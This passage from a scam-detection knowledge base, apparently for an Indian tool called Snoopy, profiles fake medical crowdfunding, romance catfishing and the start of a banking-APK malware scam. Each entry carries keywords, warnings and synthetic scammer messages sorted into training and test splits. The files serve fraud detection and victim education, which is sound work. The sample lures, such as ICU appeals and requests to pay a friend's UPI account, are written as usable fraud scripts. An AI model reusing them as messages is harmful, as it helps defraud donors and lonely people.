      'Keep screenshots of the lookalike UPI handle, link, and transaction UTRs.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file a complaint at cybercrime.gov.in.',
      'Report the fake charity handle on the messaging platform.'
    ],
    extra_cross_refs: [
      { scam_id: 54, relation: 'shared_pretext' },
      { scam_id: 72, relation: 'impersonation_sibling' }
    ],
    likely_next: [29, 31, 54],
    extra_sources: [
      {
        title: 'NGO Darpan — Official Directory of Registered NGOs',
        publisher: 'NITI Aayog, Government of India',
        url: 'https://ngodarpan.gov.in/',
        supports: 'Official Government of India portal to verify registered NGOs, office bearers, and registration status before donating.'
      }
    ]
  },

  29: {
    aliases: ['Fake Medical Crowdfunding Scam', 'Ketto/Milaap Deceased-Patient Scam', 'Inflated Surgery Fundraiser Fraud', 'नकली मेडिकल क्राउडफंडिंग घोटाला'],
    category: 'impersonation_medical_crowdfunding',
    taxonomy: { domain: 'impersonation', vector: 'web_phishing', fraud_type: 'fraudulent_medical_fundraiser', impersonated_entity_type: 'none' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'low', urgency_pressure: 'high', target_vulnerability: ['empathetic_donors', 'social_media_users', 'doctors_sharing_appeals'] },
    profile: {
      what_it_is: 'Scammers steal genuine patients’ photos and hospital papers—or keep campaigns running long after a child has recovered or passed away—and promote inflated surgery goals on crowdfunding sites or cloned pages. Fake anonymous matching donors inflate credibility while donors are nudged to transfer directly to personal UPI accounts "to avoid platform fees".',
      summary: 'Fraudulent medical fundraisers reuse deceased/discharged patients’ photos, inflate surgery costs, and divert donors to personal UPI IDs to bypass platform checks.',
      boundaries: {
        includes: ['Fake or deceased-patient medical campaigns on crowdfunding portals or cloned pages', 'Direct personal UPI appeals claiming to avoid Ketto/Milaap platform fees', 'Grossly inflated hospital bill estimates with fake anonymous matching donors'],
        excludes: ['Disaster relief / PM CARES lookalike charities (#28)', 'Personal romantic crisis medical requests (#30)'],
        closest_confusable_scam_ids: [28, 30, 34]
      },
      how_it_unfolds: 'Emotional appeals showing an ICU child and forged doctor letters circulate via influencers and WhatsApp. Inflated goals (e.g., Rs. 33 lakh for a Rs. 2 lakh procedure) and fake 2x matching pledges spur urgency; once hooked, donors receive follow-up messages urging direct personal UPI transfers to avoid platform delays, with no hospital billing verification.',
      updated_variants: ['Campaigns continuing months after beneficiary discharge or death', 'Direct-to-UPI post-donation ICU emergency follow-ups', 'Cloned crowdfunding campaign pages mimicking Ketto/Milaap'],
      how_it_was_exposed: 'Exposed by Pune Mirror (deceased child crowdfunding racket), Hindustan Times (doctor-led exposure of ₹33 lakh vs ₹2 lakh surgery inflation), Times of India (Ketto/Milaap statements), and The News Minute.',
      actor_profile: 'Crowdfunding fraud networks and fake campaigners submitting forged or outdated medical records.',
      typical_targets: ['generous_online_donors', 'medical_professionals', 'whatsapp_group_members'],
      typical_channels: ['whatsapp', 'fake_website', 'email', 'instagram_dm'],
      scammer_goal: 'Diversion of medical charity funds into personal/campaigner accounts',
      what_they_steal: ['medical_donation_funds'],
      artifacts_requested: ['direct_upi_transfer', 'crowdfunding_pledge']
    },
    tactic_tags: ['emotional_manipulation', 'stolen_photos', 'fake_document', 'off_platform_move', 'social_proof', 'urgency', 'payment_request', 'escalation_chain'],
    psychological_triggers: ['compassion_urgency', 'authority_endorsement', 'social_proof', 'sunk_cost'],
    keywords_hinglish: ['bacche ka ilaaj fundraiser', 'direct upi bhejo platform fee bachegi', 'hospital bill inflated', 'deceased child campaign', 'anonymous donor 2x match', 'doctor letter fake'],
    keywords_hi: ['नकली मेडिकल क्राउडफंडिंग', 'बच्चे के इलाज के नाम पर ठगी', 'सीधे पर्सनल यूपीआई में पैसे मांगना', 'प्लेटफॉर्म फीस बचाने का बहाना', 'फर्जी अस्पताल बिल और डॉक्टर पत्र', 'मृत मरीज के नाम पर वसूली'],
    weighted_keywords: [
      { term: 'direct to avoid platform fees', lang: 'en', weight: 0.92 },
      { term: 'every minute counts', lang: 'en', weight: 0.80 },
      { term: 'hospital papers and doctor', lang: 'en', weight: 0.82 },
      { term: 'platform fee bachane ke liye direct bhejo', lang: 'hinglish', weight: 0.92 },
      { term: 'hospital se confirm kiye bina donate', lang: 'hinglish', weight: 0.85 },
      { term: 'प्लेटफॉर्म फीस बचाने के लिए सीधा ट्रांसफर', lang: 'hi', weight: 0.92 },
      { term: 'अस्पताल बिल के नाम पर सीधा यूपीआई', lang: 'hi', weight: 0.88 }
    ],
    benign_lookalikes: [
      'Hospital-verified crowdfunding campaigns where funds disburse strictly to the hospital’s official institutional billing account and status updates include verifiable hospital receipts.'
    ],
    hi_user_reports: [
      'मैंने बच्चे के इलाज के नाम से एक मेडिकल फंडरेजर देखकर Rs. 10,000 दान किए, बाद में पता चला कि बच्चा महीनों पहले गुजर चुका था और वे अब भी पैसे इकट्ठा कर रहे थे।',
      'अभियान चलाने वाले ने प्लेटफॉर्म फीस बचाने के बहाने मुझे सीधे अपने पर्सनल यूपीआई पर अतिरिक्त पैसे भेजने को कहा।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Save my 2-year-old from rare SMA! Rs. 35,00,000 needed urgently—every minute counts!', cues: ['emotional_manipulation', 'urgency', 'stolen_photos'], intervention: 'Reverse-search patient photos and verify the hospital billing desk independently.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Hospital papers attached! An anonymous donor just matched Rs. 5,00,000 on hxxps://med-fund-help[.]example/case.', cues: ['fake_document', 'social_proof', 'lookalike_domain'], intervention: 'Check whether the campaign is hosted on a real platform and verified with the hospital.', risk: 'high' },
      { phase: 'extraction', phrase: 'Donate now via the campaign link or quick UPI 98xxxxxx12 before the 24-hour matching window ends.', cues: ['payment_request', 'deadline'], intervention: 'Prefer campaigns that disburse directly to the hospital’s verified billing account.', risk: 'high' },
      { phase: 'escalation', phrase: 'Thank you for donating! ICU needs Rs. 50,000 tonight—send directly to our personal UPI to avoid platform fees.', cues: ['off_platform_move', 'escalation_chain'], intervention: 'Never bypass platform escrow via personal UPI transfers "to save fees".', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Patient already discharged or deceased; funds withdrawn with zero hospital utilization bills.', cues: ['fake_receipt'], intervention: 'Report the campaign to the crowdfunding platform trust-and-safety team and 1930.', risk: 'high' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'My 2-year-old is fighting SMA. We need Rs. 16,00,000 for the injection. Please donate at hxxps://save-aarav-med[.]example/donate. Every minute counts. Hospital papers and doctor letter are attached. Please share with your friends.', signals: ['emotional_manipulation', 'link_click', 'urgency', 'viral_forwarding'], next: 'Campaign inflates urgency and nudges donors toward direct personal UPI transfers.', interv: 'Confirm the patient’s admission directly with the named hospital before donating.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Help Rohan fight cancer. Goal Rs. 33,00,000. Rs. 14,50,000 raised. An anonymous donor will match your donation 2x for the next 24 hours. Donate via UPI 98xxxxxx12 or the instant button at hxxps://cancer-care-fund[.]example/pay.', signals: ['social_proof', 'deadline', 'payment_request', 'lookalike_domain'], next: 'Donors are contacted afterward for direct off-platform ICU emergency transfers.', interv: 'Check whether the surgery cost is realistic and avoid paying to personal phone numbers.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Thank you for donating earlier. The hospital now needs Rs. 45,000 more for ICU tonight. Please transfer directly to 98xxxxxx45 to avoid platform fees and settlement delays. We will send the final bill later.', signals: ['off_platform_move', 'escalation_chain', 'urgency'], next: 'Direct personal transfers bypass platform audits and cannot be recovered.', interv: 'Never send off-platform donations to avoid platform fees; ask for the hospital’s official account.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Forwarded from doctors group: Verified emergency case at City Neuro Hospital. Signed doctor estimate Rs. 22,00,000 attached. Contribute immediately on hxxps://med-help-desk[.]example/icu.', signals: ['social_proof', 'fake_document', 'emotional_manipulation'], next: 'Borrowed doctor credibility convinces donors without calling the hospital.', interv: 'Even when forwarded by acquaintances, verify independently with the hospital billing desk.' },
      { stage_no: 0, lang: 'en', channel: 'fake_website', source_type: 'user_report', split: 'held_out_synthetic', text: 'I donated Rs. 10,000 to a child’s medical fundraiser after seeing hospital papers, only to learn later that the child had died months earlier and the campaigner was still collecting money.', signals: ['stolen_photos', 'fake_document', 'emotional_manipulation'], next: 'Campaign stays live until reported to platform and police.', interv: 'Report the campaign URL and payment details to the platform and cybercrime.gov.in.' },
      { stage_no: 1, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Mere 3 saal ke bete ke heart operation ke liye aaj Rs. 8,00,000 chahiye, har minute keemti hai! Hospital letter attached hai, hxxps://child-icu-fund[.]example/help pe madad karein aur forward karein.', signals: ['emotional_manipulation', 'urgency', 'viral_forwarding'], next: 'Baad mein platform fee bachane ke naam par personal UPI manga jayega.', interv: 'Donate karne se pehle hospital ke official number par call karke patient confirm karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'email', source_type: 'scammer_message', split: 'dev', text: 'Donate karne ke liye shukriya. Hospital ko abhi ICU ke liye Rs. 35,000 aur turant chahiye. Platform delay aur fees se bachne ke liye seedha 98xxxxxx12 pe UPI kar dein.', signals: ['off_platform_move', 'escalation_chain', 'payment_request'], next: 'Personal UPI par gaya paisa campaigner withdraw kar lega.', interv: 'Platform fee bachane ke naam par kabhi personal account mein paisa mat bhejein.' },
      { stage_no: 1, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'मेरे 2 साल के बच्चे की गंभीर सर्जरी के लिए आज Rs. 15,00,000 की सख्त जरूरत है। डॉक्टर का पत्र संलग्न है, कृपया लिंक hxxps://save-child-care[.]example/donate पर तुरंत मदद करें।', signals: ['emotional_manipulation', 'urgency', 'link_click'], next: 'अस्पताल की पुष्टि के बिना भावनात्मक दबाव में दान कराया जाएगा।', interv: 'अस्पताल से सीधे संपर्क करके मरीज और बिल की सत्यता की जांच जरूर करें।' },
      { stage_no: 4, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'आपकी मदद के लिए धन्यवाद। आईसीयू खर्च के लिए अभी Rs. 25,000 और चाहिए, कृपया प्लेटफॉर्म शुल्क से बचने के लिए सीधे यूपीआई 98xxxxxx12 पर भेज दें।', signals: ['off_platform_move', 'escalation_chain', 'payment_request'], next: 'सीधे खाते में पैसे जाने के बाद कोई अस्पताल रसीद नहीं मिलेगी।', interv: 'सीधे निजी यूपीआई पर भुगतान न करें; केवल अस्पताल के आधिकारिक खाते में ही सहायता दें।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'मैंने एक मेडिकल फंडरेजर में Rs. 10,000 दान किए थे, लेकिन बाद में पता चला कि मरीज बहुत पहले डिस्चार्ज हो चुका था और नकली बिल दिखाकर पैसे वसूले जा रहे थे।', signals: ['stolen_photos', 'fake_document', 'emotional_manipulation'], next: 'अन्य दानदाताओं को बचाने के लिए तुरंत शिकायत दर्ज करें।', interv: 'क्राउडफंडिंग प्लेटफॉर्म की सेफ्टी टीम और 1930 व cybercrime.gov.in पर रिपोर्ट करें।' },
      { stage_no: 5, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'Campaign Update: Target goal reached and fundraiser closed. Individual hospital utilization bills cannot be shared due to patient confidentiality.', signals: ['fake_receipt', 'escalation_chain'], next: 'Campaigner withdraws funds and removes contact channels with no verifiable hospital receipt.', interv: 'Report the campaign immediately to the crowdfunding platform’s trust team and 1930.' }
    ],
    warning: {
      en: 'This closely matches a Crowdfunding Fraud / Fake Medical Fundraiser pattern. Snoopy highlights pattern risk rather than certainty, but requests to bypass platform escrow via personal UPI transfers or unverified ICU appeals carry high fraud risk. Confirm directly with the named hospital.',
      hinglish: 'Yeh message Fake Medical Fundraiser pattern se milta-julta lag raha hai. Platform fee bachane ke naam par personal UPI par paisa mangwana aksar fraud hota hai. Help karne se pehle hospital se confirm zaroor karein.',
      hi: 'यह संदेश नकली मेडिकल क्राउडफंडिंग घोटाले जैसा प्रतीत होता है। प्लेटफॉर्म शुल्क बचाने के बहाने निजी यूपीआई पर पैसे मंगवाना और बिना सत्यापन वाले बिल धोखाधड़ी के संकेत हैं। दान करने से पहले सीधे अस्पताल से पुष्टि करें।'
    },
    preventive_actions: [
      'Call the named hospital’s official billing desk to verify the patient and treatment estimate before donating.',
      'Never transfer money to a campaigner’s personal UPI/bank account to "avoid platform fees".',
      'Check if funds go directly to the hospital and look for reverse-searched reused photos.'
    ],
    recovery: [
      'Alert the crowdfunding platform immediately to freeze undisbursed payouts.',
      'Dispute direct UPI transfers with your bank and retain campaign URLs and screenshots.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and report at cybercrime.gov.in.',
      'File a fraud report with the hosting crowdfunding platform’s grievance officer.'
    ],
    extra_cross_refs: [
      { scam_id: 72, relation: 'shared_pretext' }
    ],
    likely_next: [28, 34],
    extra_sources: []
  },

  30: {
    aliases: ['Tinder/Shaadi Catfishing Scam', 'Fake Doctor/Army Romance Trap', 'AI Persona Matrimony/Dating Fraud', 'कैटफिशिंग / फर्जी रोमांस जालसाजी'],
    category: 'romance_social_catfishing',
    taxonomy: { domain: 'romance_social', vector: 'social_dm', fraud_type: 'fabricated_persona_romance_extortion', impersonated_entity_type: 'none' },
    risk_level: 'high',
    severity: { financial_impact: 'critical', identity_risk: 'medium', urgency_pressure: 'medium', target_vulnerability: ['singles', 'lonely_professionals', 'matrimony_users'] },
    profile: {
      what_it_is: 'Fraudsters build elaborate fake romantic or marriage personas using stolen photos, voice notes, and short pre-recorded clips—posing as doctors, NRI professionals, or army officers. After months of daily grooming on WhatsApp, they invent hospital emergencies, visa hurdles, or customs parcel fees to siphon lakhs into third-party accounts.',
      summary: 'Fake dating/matrimony personas groom victims over months with stolen photos and voice notes, then extract lakhs for fake medical, visa, or customs crises.',
      boundaries: {
        includes: ['Long-term fake dating/matrimony personas extracting money for medical, travel, or gift-customs crises', 'Voice notes and pre-recorded clips masking an impersonator’s real gender or identity', 'Transfers routed to a "friend’s" or third-party account'],
        excludes: ['Instant video-call nudity blackmail (#26)', 'Structured matrimonial fee-or-dowry package fraud (#77)', 'Pure crypto-trading pig-butchering investment apps (#16/#78)'],
        closest_confusable_scam_ids: [10, 16, 26, 77]
      },
      how_it_unfolds: 'Matching on Tinder, Instagram, or a matrimonial site, the persona quickly shifts to nightly WhatsApp affection and promises of marriage. Once emotional trust is cemented, crises strike—a mother in ICU, blocked salary account, or army leave/gift customs clearance—pushing repeated transfers to friends’ accounts before vanishing when an in-person meeting is demanded.',
      updated_variants: ['Male syndicates running female voice-modulated/AI-cloned doctor or bride personas', 'Long-con matrimonial profiles collecting lakhs across multiple victims simultaneously', 'Hybrid romance-to-customs-gift or crypto-investment pivot'],
      how_it_was_exposed: 'Documented by The Hindu (Chennai ₹27 lakh Tinder "Monisha" arrest) and Times of India (Lucknow ₹1.92 crore fake woman trap, Ahmedabad ₹10-friend "Kinjal Patel" bride fraud, Noida ₹4.5 lakh marriage scam).',
      actor_profile: 'Solo catfishers and organized romance-scam syndicates using stolen portfolios and mule beneficiaries.',
      typical_targets: ['working_singles', 'matrimony_registrants', 'divorced_or_elderly_individuals'],
      typical_channels: ['dating_app', 'whatsapp', 'instagram_dm', 'email'],
      scammer_goal: 'Sustained financial extraction via emotional dependency and fabricated crises',
      what_they_steal: ['repeated_bank_and_upi_transfers', 'personal_intimate_secrets'],
      artifacts_requested: ['medical_emergency_transfer', 'customs_or_visa_fee', 'third_party_account_transfer']
    },
    tactic_tags: ['stolen_photos', 'off_platform_move', 'emotional_manipulation', 'secrecy', 'payment_request', 'escalation_chain', 'fake_document', 'urgency'],
    psychological_triggers: ['loneliness_affection', 'future_promise', 'sunk_cost', 'empathy_guilt'],
    keywords_hinglish: ['shaadi karunga paise bhejo', 'maa icu mein hai emergency', 'friend ke account mein bhej do', 'customs gift clearance fee', 'milne se mana karta hai', 'tinder match paisa maang raha'],
    keywords_hi: ['फर्जी डेटिंग या शादी प्रोफाइल', 'अस्पताल इमरजेंसी के नाम पर पैसे', 'दोस्त के खाते में ट्रांसफर करने को कहा', 'कस्टम्स या वीजा फीस की मांग', 'लाइव वीडियो कॉल और मिलने से बचना', 'रोमांस के जाल में लाखों की ठगी'],
    weighted_keywords: [
      { term: 'mother is in icu', lang: 'en', weight: 0.88 },
      { term: 'transfer to my friend', lang: 'en', weight: 0.90 },
      { term: 'customs clearance for a gift', lang: 'en', weight: 0.90 },
      { term: 'hospital emergency ke liye paise bhejo', lang: 'hinglish', weight: 0.90 },
      { term: 'friend ke account mein transfer karo', lang: 'hinglish', weight: 0.90 },
      { term: 'आईसीयू इलाज के लिए पैसे भेजें', lang: 'hi', weight: 0.90 },
      { term: 'मिलने का वादा करके लगातार पैसे मांगना', lang: 'hi', weight: 0.90 }
    ],
    benign_lookalikes: [
      'Genuine online connections willing to verify identity over unscripted live video calls and meet safely in public without ever asking for emergency money or third-party transfers.'
    ],
    hi_user_reports: [
      'ट्विटर और डेटिंग ऐप पर मिली एक प्रोफाइल ने खुद को डॉक्टर बताकर महीनों तक बात की, फिर मां के अस्पताल के इलाज के नाम पर आठ महीनों में Rs. 27,00,000 ठग लिए।',
      'जब मैंने सीधे मिलने की जिद की तो सच सामने आया कि वह फर्जी प्रोफाइल कोई पुरुष चला रहा था।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Hi, I am Dr. Monisha / Captain Arjun. Loved your profile—let us talk privately on WhatsApp.', cues: ['stolen_photos', 'off_platform_move'], intervention: 'Reverse-search profile photos and check account history before investing trust.', risk: 'low' },
      { phase: 'trust_building', phrase: 'I feel a deep soulmate connection with you; let us keep our relationship private until I visit India to marry you.', cues: ['emotional_manipulation', 'secrecy'], intervention: 'Beware rapid love-bombing, marriage promises, and requests to keep things secret from family.', risk: 'medium' },
      { phase: 'extraction', phrase: 'My mother is in ICU and my salary is stuck—send Rs. 45,000 to my friend’s UPI 98xxxxxx12, I will repay next week.', cues: ['payment_request', 'urgency'], intervention: 'Never send money to an online match—especially into a third party’s bank or UPI account.', risk: 'critical' },
      { phase: 'escalation', phrase: 'The hospital needs Rs. 2,50,000 today / airport customs seized my gift parcel—here is the bill, please help!', cues: ['escalation_chain', 'fake_document'], intervention: 'Escalating crises and forged receipts indicate a long-con scam; cut off financial support.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Sorry, flight cancelled again—send Rs. 80,000 visa clearance or I cannot come. (Blocks when confronted)', cues: ['escalation_chain'], intervention: 'Stop all transfers, save chats and beneficiary accounts, and report to 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_message', text: 'Hi, I am Monisha, a doctor in Chennai. I feel a real connection with you. My mother is in ICU right now and I need Rs. 45,000 for her treatment until my salary clears. I promise I will return it next week.', signals: ['emotional_manipulation', 'payment_request', 'urgency'], next: 'Emergencies repeat over months with forged hospital bills and excuses against meeting.', interv: 'Never transfer money to someone you have only met online, regardless of the story.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'The hospital is asking for Rs. 1,20,000 today. Please transfer to my friend’s account 98xxxxxx12 or ritu.care@ybl, I do not have access to my own account right now. I will explain everything when we meet.', signals: ['payment_request', 'escalation_chain', 'urgency'], next: 'Money goes into mule accounts while the persona invents fresh crises.', interv: 'Requests to pay a third-party account are a major fraud marker; stop sending money.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'I am an army officer posted in Kabul. I need Rs. 85,000 for emergency leave and customs clearance for a gift parcel I sent you. I will come to India and marry you next month, trust me.', signals: ['authority_impersonation', 'emotional_manipulation', 'advance_fee'], next: 'Fake customs agents may also call demanding extra clearance taxes.', interv: 'Do not pay customs or leave fees for online acquaintances; block and report.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'dating_app', source_type: 'scammer_message', split: 'train', text: 'You seem so genuine compared to everyone here. Let us switch to WhatsApp 98xxxxxx45 so we can chat properly—I rarely open this app.', signals: ['off_platform_move', 'stolen_photos'], next: 'Daily grooming builds trust before the first financial crisis is introduced.', interv: 'Stay on-platform longer and verify identity via a clear, unscripted live video call.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'held_out_synthetic', text: 'I matched with someone claiming to be a doctor on a dating app, talked for eight months, and sent Rs. 27,00,000 for supposed hospital bills before discovering it was a fake persona.', signals: ['stolen_photos', 'emotional_manipulation', 'escalation_chain'], next: 'Money is layered through mule accounts.', interv: 'Stop all contact immediately and report all beneficiary accounts to 1930 and cybercrime.gov.in.' },
      { stage_no: 2, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Jaan tumse sachcha connection feel hota hai, agle mahine shaadi ki baat karenge. Abhi mummy ICU mein hain aur mera card block hai, please Rs. 50,000 mere friend 98xxxxxx12 ko bhej do.', signals: ['emotional_manipulation', 'payment_request', 'urgency'], next: 'Pehli madad ke baad har hafte nayi emergency aayegi.', interv: 'Online mile kisi vyakti ko, khaaskar kisi dost ke account mein, paise mat bhejein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'dev', text: 'Main London se tumhare liye gift aur ring bheji hai, par Delhi customs ne Rs. 65,000 clearance maanga hai. Please pay kar do, main India aake sab settle kar dunga.', signals: ['emotional_manipulation', 'advance_fee', 'escalation_chain'], next: 'Nakli customs officer ka call aake aur tax maanga jayega.', interv: 'Online relationship mein gift customs ya visa fee kabhi mat bhejein.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'मुझे तुम पर पूरा भरोसा है और हम जल्द मिलेंगे। अभी मेरी मां अस्पताल के आईसीयू में हैं और मेरा खाता फ्रीज है, कृपया आज Rs. 40,000 मेरे दोस्त के यूपीआई 98xxxxxx12 पर भेज दो।', signals: ['emotional_manipulation', 'payment_request', 'urgency'], next: 'पैसे देने के बाद लगातार नई मजबूरियां बताकर लाखों रुपये वसूले जाएंगे।', interv: 'बिना आमने-सामने मिले किसी ऑनलाइन परिचय को आर्थिक मदद न भेजें।' },
      { stage_no: 4, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'मैं विदेश में तैनात हूं और अगले महीने भारत आकर तुमसे शादी करूंगा। अभी इमरजेंसी छुट्टी और गिफ्ट कस्टम क्लियरेंस के लिए Rs. 90,000 तुरंत भेज दो, किसी को मत बताना।', signals: ['emotional_manipulation', 'secrecy', 'advance_fee'], next: 'भुगतान करने पर नकली कस्टम्स शुल्क के नाम पर और रकम मांगी जाएगी।', interv: 'यह रोमांस स्कैम के लक्षण हैं; तुरंत संपर्क तोड़ें और कोई धनराशि न भेजें।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'शादी प्रोफाइल और व्हाट्सएप पर दो साल तक बात करने के बाद अस्पताल व वीजा खर्च के नाम पर लाखों रुपये ले लिए गए। बाद में पता चला प्रोफाइल नकली थी।', signals: ['stolen_photos', 'emotional_manipulation', 'escalation_chain'], next: 'बैंक विवरण के आधार पर तुरंत साइबर शिकायत दर्ज कराएं।', interv: 'चैट, प्रोफाइल फोटो और बैंक ट्रांसफर विवरण के साथ 1930 पर कॉल करें।' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'I am detained at immigration right before boarding to meet you! Send Rs. 95,000 penalty right now to 98xxxxxx12 or I am deported and we can never meet.', signals: ['escalation_chain', 'emotional_manipulation', 'urgency'], next: 'Once confronted about meeting in person, the account blocks the victim.', interv: 'Cut off all transfers immediately and report all recipient bank/UPI accounts on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Catfishing / Fabricated Persona Romance Scam pattern. Snoopy flags pattern risk rather than certainty, but requests for emergency money, customs/visa fees, or third-party account transfers from someone you have never met in person carry extreme risk.',
      hinglish: 'Yeh message Catfishing / Romance Scam pattern se milta-julta lag raha hai. Bina mile online dost ya partner ke liye hospital, customs ya third-party account mein paise bhejna bahut risky hota hai. Parivar se baat karein aur paise mat bhejein.',
      hi: 'यह संदेश कैटफिशिंग और फर्जी रोमांस घोटाले के पैटर्न जैसा है। बिना व्यक्तिगत रूप से मिले किसी ऑनलाइन परिचित को अस्पताल, वीजा, कस्टम्स या किसी तीसरे व्यक्ति के खाते में पैसे भेजना अत्यंत जोखिम भरा है।'
    },
    preventive_actions: [
      'Never send money, gifts, or customs fees to someone you have only met online.',
      'Be wary of excuses that prevent unscripted live video calls or in-person meetings.',
      'Verify profile photos with a reverse image search and discuss large requests with trusted family.'
    ],
    recovery: [
      'Cut off all financial transfers immediately and block the persona across all apps.',
      'Collect bank transfer UTRs, chat logs, and profile screenshots for investigation.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file a complaint at cybercrime.gov.in.',
      'Report the fake profile on the dating/matrimony platform.'
    ],
    extra_cross_refs: [
      { scam_id: 10, relation: 'shared_pretext' },
      { scam_id: 16, relation: 'impersonation_sibling' },
      { scam_id: 74, relation: 'escalation_neighbor' },
      { scam_id: 77, relation: 'shared_pretext' }
    ],
    likely_next: [26, 74, 77],
    extra_sources: []
  },

  31: {
    aliases: ['Malicious Bank Update APK Scam', 'RTO e-Challan APK Malware', 'Fake Google Play Bank App Fraud', 'नकली बैंकिंग ऐप / एपीके मैलवेयर स्कैम'],
    category: 'malware_apk_sideload',
    taxonomy: { domain: 'malware_remote', vector: 'app_install', fraud_type: 'sideloaded_malicious_banking_apk', impersonated_entity_type: 'bank' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'critical', urgency_pressure: 'high', target_vulnerability: ['android_users', 'credit_card_holders', 'vehicle_owners'] },
    profile: {
      what_it_is: 'Fraudsters send WhatsApp or SMS messages claiming a bank card is blocked, KYC is pending, electricity will be cut, or an RTO e-challan is due, pushing an `.apk` file or a fake Play Store listing. Once installed with SMS and Accessibility permissions, the malware reads OTPs, overlays fake bank screens, and drains accounts.',
      summary: 'WhatsApp/SMS lures push malicious banking or e-challan APKs that abuse SMS and Accessibility permissions to steal OTPs and drain accounts.',
      boundaries: {
        includes: ['Malicious .apk files disguised as bank KYC/credit-limit updates, RTO e-challans, or utility apps', 'Lookalike Play Store listings asking for SMS, overlay, or Accessibility permissions'],
        excludes: ['Windows/Mac clipboard PowerShell ClickFix lures (#33)', 'Fake browser login popups without APK install (#32)'],
        closest_confusable_scam_ids: [20, 49, 63, 67]
      },
      how_it_unfolds: 'An urgent WhatsApp or SMS warns of a blocked SBI/HDFC/Kotak card or unpaid challan and provides a direct `.apk` download link. After sideloading, the app requests SMS, Accessibility, and overlay permissions, captures card numbers and PINs via a cloned UI, forwards incoming OTPs silently to attackers, and drains accounts within minutes.',
      updated_variants: ['RTO Challan.apk and PM Kisan.apk WhatsApp malware waves', 'AI-generated fake banking APKs sold across Jamtara syndicates', 'Credit-card reward-point redemption APK links'],
      how_it_was_exposed: 'Reported by Hindustan Times (Delhi CA Kotak APK ₹75,694 loss), Times of India (Ahmedabad ₹6.97 lakh fake banking app; Kanpur ₹64 crore fake APK syndicate), and CERT-In Advisory CICA-2026-3492.',
      actor_profile: 'Android banking-trojan developers and cyber-fraud operators distributing sideloaded APKs.',
      typical_targets: ['android_smartphone_users', 'bank_card_holders', 'vehicle_owners'],
      typical_channels: ['whatsapp', 'sms', 'telegram', 'fake_website'],
      scammer_goal: 'Device-level SMS/OTP interception and full banking drain',
      what_they_steal: ['sms_otps', 'card_pins_and_netbanking', 'bank_balances'],
      artifacts_requested: ['apk_sideload_install', 'accessibility_permission', 'sms_permission', 'card_pin']
    },
    tactic_tags: ['apk_install', 'malware_delivery', 'brand_impersonation', 'urgency', 'link_click', 'credential_harvest', 'otp_request', 'lookalike_domain'],
    psychological_triggers: ['fear_of_account_freeze', 'deadline_panic', 'brand_familiarity', 'convenience'],
    keywords_hinglish: ['bank update apk install', 'rto echallan apk download', 'credit card limit update apk', 'permission allow kiya phone hang', 'whatsapp pe apk aaya'],
    keywords_hi: ['नकली बैंक ऐप एपीके', 'व्हाट्सएप से एपीके डाउनलोड', 'केवाईसी अपडेट एपीके फाइल', 'आरटीओ ई-चालान एपीके', 'एसएमएस और एक्सेसिबिलिटी परमिशन', 'इंस्टॉल करते ही पैसे कटे'],
    weighted_keywords: [
      { term: 'update apk', lang: 'en', weight: 0.94 },
      { term: 'accessibility and overlay permissions', lang: 'en', weight: 0.94 },
      { term: 'rto challan', lang: 'en', weight: 0.88 },
      { term: 'whatsapp pe bank apk install', lang: 'hinglish', weight: 0.94 },
      { term: 'kyc ke liye apk download', lang: 'hinglish', weight: 0.94 },
      { term: 'केवाईसी के लिए एपीके इंस्टॉल करें', lang: 'hi', weight: 0.94 },
      { term: 'ई-चालान एपीके डाउनलोड करें', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Official banking apps installed exclusively from Google Play Store or Apple App Store under the bank’s verified developer account, never distributed as `.apk` files over WhatsApp or SMS.'
    ],
    hi_user_reports: [
      'व्हाट्सएप पर एसबीआई कार्ड अपडेट करने के लिए एक एपीके फाइल आई। इंस्टॉल करते ही वह असली बैंक ऐप जैसा दिखा और कार्ड नंबर व पिन मांगने लगा।',
      'कुछ ही मिनटों में मेरा फोन हैक हो गया और खाते से Rs. 6,97,000 कट गए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Dear Customer, your SBI Card is blocked / RTO e-Challan unpaid—update today to avoid penalty.', cues: ['brand_impersonation', 'urgency'], intervention: 'Ignore urgent card-block or challan threats from unknown WhatsApp/SMS senders.', risk: 'medium' },
